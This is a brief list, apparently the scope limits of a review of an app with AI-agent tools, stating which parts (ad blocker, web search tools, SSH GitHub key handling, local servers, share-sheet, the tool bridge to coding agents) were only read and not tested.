- A PC answer that is huge or late was not tried (time limits read).
- Ad blocker: settings and downloads read; matching of rules on real pages not tried. Compiling very big lists not timed.
- `web_search` engines, `screenshot_page`, Exa and r.jina.ai: only read (outside services).
- SSH: there is no host list; the GitHub key and its host key (fixed in the app, checked strictly) belong to the GitHub area. A changed host key was not tried.
- Local servers (127.0.0.1) in the browser and the served workspace: only existing tests looked at.
- `share-sheet`: read only. Browse Chub / BotBooru: only the page side read.
- Tools as Claude Code, Codex and Antigravity get them: the shared code is the same, the way through the bridge was not tried.
